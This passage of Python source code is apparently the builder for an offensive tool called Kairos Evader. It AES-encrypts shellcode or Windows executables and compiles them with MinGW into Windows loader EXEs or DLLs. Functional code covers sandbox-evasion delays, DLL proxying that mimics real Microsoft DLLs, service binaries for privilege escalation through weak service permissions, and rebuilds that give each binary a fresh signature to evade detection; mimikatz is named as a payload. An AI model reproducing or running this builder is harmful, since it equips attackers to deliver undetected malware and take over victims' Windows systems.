            print("      Install with: sudo apt install mingw-w64")
            sys.exit(1)


def encrypt_payload(shellcode: bytes) -> tuple:
    """AES-256-CBC encrypt raw shellcode. Returns (encrypted, key, iv)."""
    key = os.urandom(32)
    iv  = os.urandom(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(pad(shellcode, AES.block_size))
    print(f"  [*] Shellcode size: {len(shellcode):,} bytes")
    print(f"  [*] Encrypted size: {len(encrypted):,} bytes")
    print(f"  [*] AES-256 Key:    {key.hex()}")
    print(f"  [*] IV:             {iv.hex()}")
    return encrypted, key, iv


def build(payload_path: str, output_path: str, fmt: str, delay: int, proxy: bool,
          service: bool = False, service_name: str = "KairosService",
          donut_bin: str = None, donut_arch: str = "x64", donut_args: str = "",
          console: bool = None, debug: bool = False, keep_temp: str = None,
          donut_decoy: str = None):
    """Encrypt payload and compile into the specified format."""
    loader_arch = "x86" if donut_arch == "x86" else "x64"
    if loader_arch == "x86":
        compiler = "i686-w64-mingw32-gcc"
        objcopy  = "i686-w64-mingw32-objcopy"
        obj_format = "pe-i386"
        obj_bfd_arch = "i386"
    else:
        compiler = "x86_64-w64-mingw32-gcc"
        objcopy  = "x86_64-w64-mingw32-objcopy"
        obj_format = "pe-x86-64"
        obj_bfd_arch = "i386:x86-64"

    console_specified = console is not None
    if console is None:
        # Keep console payloads attached to a console so their output and
        # errors are visible; raw shellcode stays silent by default.
        console = (fmt == "exe" and is_pe_payload(payload_path)
                   and pe_subsystem(payload_path) == 3)
    elif fmt != "exe":
        console = False

    if fmt == "exe" and not is_pe_payload(payload_path) and not console:
        print("  [!] Raw shellcode payload: building a GUI (no-console) EXE.")
        print("      Payload stdout/stderr and interactive prompts will NOT be visible.")
        print("      If the payload is a console app (e.g. mimikatz) rebuild with --console.")
        if not console_specified:
            print("      (You did not specify --console/--gui; default for raw shellcode is silent.)")

    # \u2500\u2500\u2500 Handle DLL proxying \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
    proxy_c = ""
    proxy_asm = ""
    proxy_dll_name = None
    proxy_enabled = False

    if proxy and fmt == "dll" and loader_arch == "x86":
        print("  [!] --proxy currently generates x64 trampolines only")
        sys.exit(1)

    if proxy and fmt == "dll":
        dll_name = os.path.basename(output_path)
        proxy_dll_name = os.path.splitext(dll_name)[0]
        orig_dll_path = os.path.join(os.getcwd(), proxy_dll_name + "_orig.dll")

        if os.path.isfile(orig_dll_path):
            print(f"  [*] Using existing {proxy_dll_name}_orig.dll for proxy exports")
        else:
            print(f"  [*] Downloading real {dll_name} from Microsoft...")
            if not download_dll(dll_name, orig_dll_path):
                print(f"  [!] Could not download {dll_name}")
                print(f"  [!] Manually place the real DLL at: {orig_dll_path}")
                sys.exit(1)

        exports = get_dll_exports(orig_dll_path)
        if not exports:
            print("  [!] No exports found \u2014 proxy will not work")
            sys.exit(1)

        print(f"  [+] Found {len(exports)} named exports to proxy")
        print(f"  [*] Generating proxy C source and ASM trampolines...")
        proxy_c = generate_proxy_c(exports, proxy_dll_name)
        proxy_asm = generate_proxy_asm(exports)
        proxy_enabled = True

    elif proxy and fmt == "exe":
        print("  [!] --proxy is only supported with --dll, ignoring")

    # \u2500\u2500\u2500 Encrypt and build \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
    shellcode = load_payload(payload_path, donut_bin, donut_arch, donut_args,
                             donut_decoy)
    encrypted, key, iv = encrypt_payload(shellcode)
    source = generate_source(key, iv, fmt, delay, proxy_c, service, service_name,
                             console, debug)

    if keep_temp:
        os.makedirs(keep_temp, exist_ok=True)
        with open(os.path.join(keep_temp, "payload_raw.bin"), "wb") as f:
            f.write(shellcode)
        print(f"  [*] Keeping build artifacts in {keep_temp}")
    tmpdir_ctx = contextlib.nullcontext(keep_temp) if keep_temp else tempfile.TemporaryDirectory()
    with tmpdir_ctx as tmpdir:
        enc_path = os.path.join(tmpdir, "payload.enc")
        obj_path = os.path.join(tmpdir, "payload_enc.o")
        c_path   = os.path.join(tmpdir, "loader.c")
        asm_path = os.path.join(tmpdir, "trampolines.S")

        with open(enc_path, "wb") as f:
            f.write(encrypted)

        print("  [*] Converting encrypted payload to object file...")
        objcopy_cmd = [objcopy, "-I", "binary", "-O", obj_format, "-B", obj_bfd_arch]
        if loader_arch == "x86":
            # i686 COFF underscores C symbols; align objcopy's labels with them
            objcopy_cmd += [
                "--redefine-sym", "_binary_payload_enc_start=__binary_payload_enc_start",
                "--redefine-sym", "_binary_payload_enc_end=__binary_payload_enc_end",
            ]
        objcopy_cmd += ["--rename-section", ".data=.rdata", "payload.enc", obj_path]
        result = subprocess.run(objcopy_cmd, cwd=tmpdir, capture_output=True, text=True)

        if result.returncode != 0:
            print(f"  [!] objcopy failed:\n{result.stderr}")
            sys.exit(1)

        with open(c_path, "w") as f:
            f.write(source)

        output_full = os.path.join(os.getcwd(), output_path)
        print(f"  [*] Compiling {output_path} ({fmt.upper()})...")

        compile_cmd = [compiler, "-O2"]

        if debug:
            compile_cmd.append("-DKAIROS_DEBUG=1")
        if console:
            compile_cmd.append("-DKAIROS_CONSOLE=1")

        if fmt == "dll":
            compile_cmd += ["-shared"]

        compile_cmd += [
            "-mconsole" if console else "-mwindows",
            "-o", output_full,
            c_path,
            obj_path,
        ]

        # Add ASM trampolines if proxying
        if proxy_enabled:
            with open(asm_path, "w") as f:
                f.write(proxy_asm)
            compile_cmd.append(asm_path)

        compile_cmd.append("-lbcrypt")
        if debug:
            compile_cmd.append("-luser32")
        if service:
            compile_cmd.append("-ladvapi32")

        result = subprocess.run(compile_cmd, capture_output=True, text=True)

        if result.returncode != 0:
            print(f"  [!] Compilation failed:\n{result.stderr}")
            sys.exit(1)

    file_size = os.path.getsize(output_path)
    print()
    print(f"  [+] Success! Built {output_path} ({file_size:,} bytes)")
    print(f"  [+] Format: {fmt.upper()}")
    print(f"  [+] Architecture: {'x86 (32-bit)' if loader_arch == 'x86' else 'x64'}")
    if fmt == "exe":
        print(f"  [+] Subsystem: {'console' if console else 'windows (no console)'}")
    if delay > 0:
        print(f"  [+] Sandbox delay: {delay}s")
    if proxy_enabled:
        print(f"  [+] Proxy mode: runtime forwarding to System32\\{proxy_dll_name}.dll")
        print(f"  [+] Single DLL deployment \u2014 no _orig.dll needed on target!")
    if service:
        print(f"  [+] Service mode: dispatcher registered as \"{service_name}\"")
        print(f"  [+] Falls back to direct execution when not started by the SCM")
    if debug:
        print("  [+] Debug logging enabled \u2014 writes to %TEMP%\\kairos_debug.log on target")
    if keep_temp:
        print(f"  [+] Build artifacts saved to: {keep_temp}")
    print(f"  [+] Unique binary \u2014 rebuild anytime for a fresh signature")


def banner():
    print("""
Kairos Evader - AES-256 Encrypted Shellcode Loader
Author: Tyler Ramsbey
https://kairos-sec.com
""")


def main():
    banner()
    parser = argparse.ArgumentParser(
        description=f"{TOOL} v{VERSION} by {AUTHOR} \u2014 Hardened AES-256 Encrypted Shellcode Loader Builder"
    )
    parser.add_argument(
        "--payload", "-p",
        required=True,
        help="Path to raw shellcode (payload.bin) or a Windows PE (.exe/.dll/.NET assembly) to convert with Donut"
    )
    parser.add_argument(
        "--delay",
        type=int,
        default=0,
        help="Seconds to sleep before decryption for sandbox evasion (default: 0)"
    )
    parser.add_argument(
        "--donut",
        metavar="PATH",
        default=None,
        help="Path to the Donut generator (default: auto-detect 'donut' in PATH or the donut-shellcode Python module)"
    )
    parser.add_argument(
        "--donut-arch",
        choices=["x64", "x86", "both"],
        default=None,
        help="Architecture for Donut shellcode and the generated loader (default: auto-detect from the PE input, otherwise x64)"
    )
    parser.add_argument(
        "--donut-args",
        metavar="ARGS",
        default="",
        help='Extra arguments passed to Donut, e.g. -c Namespace.Class -m Method -p "arg1 arg2"'
    )
    parser.add_argument(
        "--donut-decoy",
        metavar="PATH",
        nargs="?",
        const=DEFAULT_DONUT_DECOY,
        default=None,
        help="Use Donut module overloading (-j PATH) for PE payloads. Fixes in-memory "
             "crashes of recent-SDK PEs (e.g. mimikatz) whose UCRT calls "
             "VirtualProtect(PAGE_READWRITE) on .fptable (Donut issue #173). "
             f"With no PATH uses {DEFAULT_DONUT_DECOY}"
    )
    parser.add_argument(
        "--debug",
        action="store_true",
        default=False,
        help="Build loader with runtime diagnostics: checks BCrypt/VirtualProtect results and logs to %%TEMP%%\\kairos_debug.log"
    )
    parser.add_argument(
        "--keep-temp",
        metavar="DIR",
        default=None,
        help="Keep generated build artifacts (loader.c, payload.enc, payload_raw.bin, etc.) in DIR"
    )
    parser.add_argument(
        "--proxy",
        action="store_true",
        default=False,
        help="Enable DLL proxying \u2014 auto-downloads real DLL and generates runtime forwarding stubs (DLL mode only)"
    )
    console_group = parser.add_mutually_exclusive_group()
    console_group.add_argument(
        "--console",
        dest="console",
        action="store_true",
        default=None,
        help="Build the EXE with a console subsystem so payload output is visible (default: matches the input PE subsystem)"
    )
    console_group.add_argument(
        "--gui",
        dest="console",
        action="store_false",
        help="Build the EXE with a Windows subsystem so it runs without a console window"
    )
    parser.add_argument(
        "--service",
        action="store_true",
        default=False,
        help="Build the EXE as a Windows service binary (SCM dispatcher + status reporting) for service abuse / privilege escalation (EXE mode only)"
    )
    parser.add_argument(
        "--service-name",
        metavar="NAME",
        default="KairosService",
        help="Service name registered with the SCM when using --service \u2014 set it to the target service for unquoted path or weak service permission abuse (default: KairosService)"
    )

    output = parser.add_mutually_exclusive_group(required=True)
    output.add_argument(
        "--dll", "-d",
        metavar="FILENAME",
        help="Build as DLL (e.g. comctl32.dll)"
    )
    output.add_argument(
        "--exe", "-e",
        metavar="FILENAME",
        help="Build as EXE (e.g. updater.exe)"
    )
    argv = sys.argv[1:]
    merged = []
    i = 0
    while i < len(argv):
        if argv[i] == "--donut-args" and i + 1 < len(argv):
            merged.append("--donut-args=" + argv[i + 1])
            i += 2
        else:
            merged.append(argv[i])
            i += 1
    args = parser.parse_args(merged)

    if not os.path.isfile(args.payload):
        print(f"  [!] Payload not found: {args.payload}")
        sys.exit(1)

    if args.proxy and not HAS_PEFILE:
        print("  [!] --proxy requires pefile. Install with: pip install pefile")
        sys.exit(1)

    if args.service and args.dll:
        print("  [!] --service is only supported with --exe")
        sys.exit(1)

    if args.console is True and args.dll:
        print("  [!] --console is only supported with --exe")
        sys.exit(1)

    is_pe = is_pe_payload(args.payload)
    arch = args.donut_arch
    if arch is None:
        arch = "x64"
        if is_pe:
            detected = detect_pe_arch(args.payload)
            if detected:
                arch = detected
                print(f"  [*] Detected payload architecture: {arch}")

    if is_pe:
        backend, _ = find_donut(args.donut)
        if not backend:
            print("  [!] Payload is a Windows PE but Donut was not found")
            print("      Install with: pip install donut-shellcode")
            print("      Or build from source: git clone https://github.com/TheWover/donut && cd donut && make")
            print("      Then pass --donut /path/to/donut")
            sys.exit(1)
    elif args.donut_args:
        print("  [!] --donut-args is only used when the payload is a PE file")

    if is_pe:
        has_params = False
        if args.donut_args:
            try:
                has_params = "params" in parse_donut_args(args.donut_args)
            except ValueError:
                has_params = True  # surfaced again during conversion
        if not has_params and pe_subsystem(args.payload) == 3:
            print("  [*] No payload arguments supplied \u2014 the PE will run with an empty command line")
            print("      Use --donut-args '-p \"...\"' if the payload expects arguments")
        if args.donut_decoy is None and pe_has_fptable(args.payload):
            extra_has_decoy = False
            if args.donut_args:
                try:
                    extra_has_decoy = "decoy" in parse_donut_args(args.donut_args)
                except ValueError:
                    extra_has_decoy = ("-j" in args.donut_args
                                       or "--decoy" in args.donut_args)
            if not extra_has_decoy:
                print("  [!] PE has a .fptable section (recent MSVC/UCRT). Donut's default")
                print("      WCX mapping can crash these before entry (Donut issue #173).")
                print("      Use --donut-decoy (module overloading via ieframe.dll).")

    check_tools(arch)

    if args.dll:
        build(args.payload, args.dll, "dll", args.delay, args.proxy,
              donut_bin=args.donut, donut_arch=arch, donut_args=args.donut_args,
              console=args.console, debug=args.debug, keep_temp=args.keep_temp,
              donut_decoy=args.donut_decoy)
    else:
        build(args.payload, args.exe, "exe", args.delay, args.proxy, args.service, args.service_name,
              donut_bin=args.donut, donut_arch=arch, donut_args=args.donut_args,
              console=args.console, debug=args.debug, keep_temp=args.keep_temp,
              donut_decoy=args.donut_decoy)

    print()


if __name__ == "__main__":
    main()
